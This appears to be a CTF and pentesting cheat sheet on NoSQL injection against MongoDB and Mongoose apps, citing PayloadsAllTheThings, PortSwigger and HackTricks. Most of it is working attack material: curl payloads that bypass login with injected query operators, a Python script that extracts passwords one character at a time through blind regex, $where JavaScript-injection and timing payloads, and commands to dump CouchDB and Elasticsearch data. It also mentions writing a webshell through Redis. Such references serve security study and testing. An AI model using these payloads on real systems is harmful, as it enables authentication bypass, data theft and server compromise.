---
title: NoSQL injection (MongoDB, Mongoose, $where, regex blind)
category: web
tags: [nosql, nosqli, mongodb, mongoose, express, $ne, $gt, $regex, $where, $in, operator injection, json, qs, auth bypass, blind extraction, nosqlmap, couchdb, redis]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md, https://portswigger.net/web-security/nosql-injection, https://book.hacktricks.wiki/en/pentesting-web/nosql-injection.html, https://github.com/codingo/NoSQLMap]
---
# NoSQL injection (MongoDB, Mongoose, $where, regex blind)

## Operator injection login bypass ($ne, $gt, $regex)
**When you see:** Node/Express + MongoDB (Mongoose), JSON login API, code like `User.findOne({username: req.body.username, password: req.body.password})`. Express `qs` parser turns `password[$ne]=x` into an object.
**Try:** Replace string values with query operator objects.
```bash
# URL-encoded body / query string (express urlencoded extended:true, PHP arrays also work)
curl -s http://target/login -d 'username=admin&password[$ne]=x'
curl -s http://target/login -d 'username[$regex]=^adm&password[$gt]='
curl -s http://target/login -d 'username[$in][]=admin&username[$in][]=administrator&password[$ne]=1'
# JSON body
curl -s http://target/login -H 'Content-Type: application/json' -d '{"username":"admin","password":{"$ne":null}}'
curl -s http://target/login -H 'Content-Type: application/json' -d '{"username":{"$gt":""},"password":{"$gt":""}}'
curl -s http://target/login -H 'Content-Type: application/json' -d '{"username":{"$regex":"^a"},"password":{"$ne":"x"}}'
```
**Pitfalls:** If the server only accepts form data, try switching to JSON anyway - `express.json()` is often also enabled. Mongoose with `sanitizeFilter` or `mongo-sanitize` strips `$` keys; check for alternative operators in nested paths, or duplicate keys (`{"id":"1","id":{"$ne":0}}` - last one wins).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md

## Blind extraction of a field with $regex
**When you see:** Bypass works (login success vs failure) but the flag is the admin's password or a secret field.
**Try:** Extract char by char with an anchored regex; first find length with `.{N}`.
```python
import requests, string
URL = "http://target/login"
charset = string.ascii_letters + string.digits + "_{}-!@"
known = ""
while True:
    for c in charset:
        r = requests.post(URL, json={"username": "admin", "password": {"$regex": "^" + __import__('re').escape(known + c)}},
                          allow_redirects=False)
        if r.status_code == 302 or "Welcome" in r.text:
            known += c; print(known); break
    else:
        break
```
```text
length probe:  password[$regex]=^.{32}$
form-encoded:  username=admin&password[$regex]=^CTF\{a
```
**Pitfalls:** Escape regex metacharacters (`{ } . * + ? | ( ) [ ] \ ^ $`). In URL-encoded mode, also encode `#`, `&`, `+`. Matching is case-sensitive unless `(?i)`. Flags with `{` need `\{`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/NoSQL%20Injection/README.md

## $where / JavaScript injection (server-side JS in MongoDB)
**When you see:** Query built with `$where` or string concatenation into a JS expression: `db.users.find({$where: "this.username == '" + u + "'"})`, `mapReduce`, `$function`, `$accumulator`.
**Try:** Break out of the JS string; use boolean conditions or sleep for blind.
```text
' || '1'=='1
' || 1==1//
'; return true; var x='
admin' && this.password.match(/^CTF\{a/) || 'a'=='b
' || this.password[0]=='C' || '
'; sleep(5000); var x='                         (blind timing; MongoDB < 4.4 sleep available in $where)
{"$where": "this.username=='admin' && this.password.length==32"}
{"$where": "sleep(3000) || true"}
```
**Pitfalls:** `$where` is disabled in MongoDB Atlas/7.x server-side JS in many configs; MongoDB 4.4+ deprecates some features. Errors like `SyntaxError: unterminated string literal` or `MongoServerError` confirm JS context.
**Sources:** https://portswigger.net/web-security/nosql-injection, https://book.hacktricks.wiki/en/pentesting-web/nosql-injection.html

## Extracting unknown field names and other data
**When you see:** You can inject operators but do not know where the flag is stored.
**Try:** Use `$where` with `Object.keys(this)` for field names (blind), or aggregation injection when a pipeline is user-controlled (`$lookup` to other collections).
```text
{"$where": "Object.keys(this)[3].match(/^fl/)"}
{"$where": "Object.keys(this).length==5"}
# aggregation pipeline injection
[{"$lookup":{"from":"flags","localField":"x","foreignField":"x","as":"leak"}}]
```
**Pitfalls:** If GET params are passed via `req.query` into `find()`, `?id[$ne]=0` returns the first doc of the collection - iterate with `$gt` on `_id`.
**Sources:** https://portswigger.net/web-security/nosql-injection

## Automated tools
**When you see:** Large surface or quick confirmation needed.
**Try:**
```bash
git clone https://github.com/codingo/NoSQLMap && cd NoSQLMap && python2 nosqlmap.py
# Burp extension: NoSQLi Scanner (matrix/Burp-NoSQLiScanner)
# nosqli (Go): nosqli scan -t "http://target/search?q=test"
```
**Pitfalls:** Tools are dated; manual operator injection is usually quicker in CTFs.
**Sources:** https://github.com/codingo/NoSQLMap

## Other NoSQL stores (Redis, CouchDB, Elasticsearch)
**When you see:** SSRF to internal Redis (6379), CouchDB `/_all_dbs`, Elasticsearch `/_search?q=`.
**Try:**
```bash
curl http://couch:5984/_all_dbs ; curl http://couch:5984/<db>/_all_docs?include_docs=true
curl 'http://es:9200/_search?q=flag&pretty'          # also /_cat/indices
# Redis via SSRF gopher (see ssrf.md): KEYS * / GET flag / CONFIG SET dir to write a webshell
```
**Pitfalls:** CouchDB 1.x/2.x CVE-2017-12635 (duplicate `roles` key) lets you create an admin user.
**Sources:** https://book.hacktricks.wiki/en/network-services-pentesting/5984-pentesting-couchdb.html
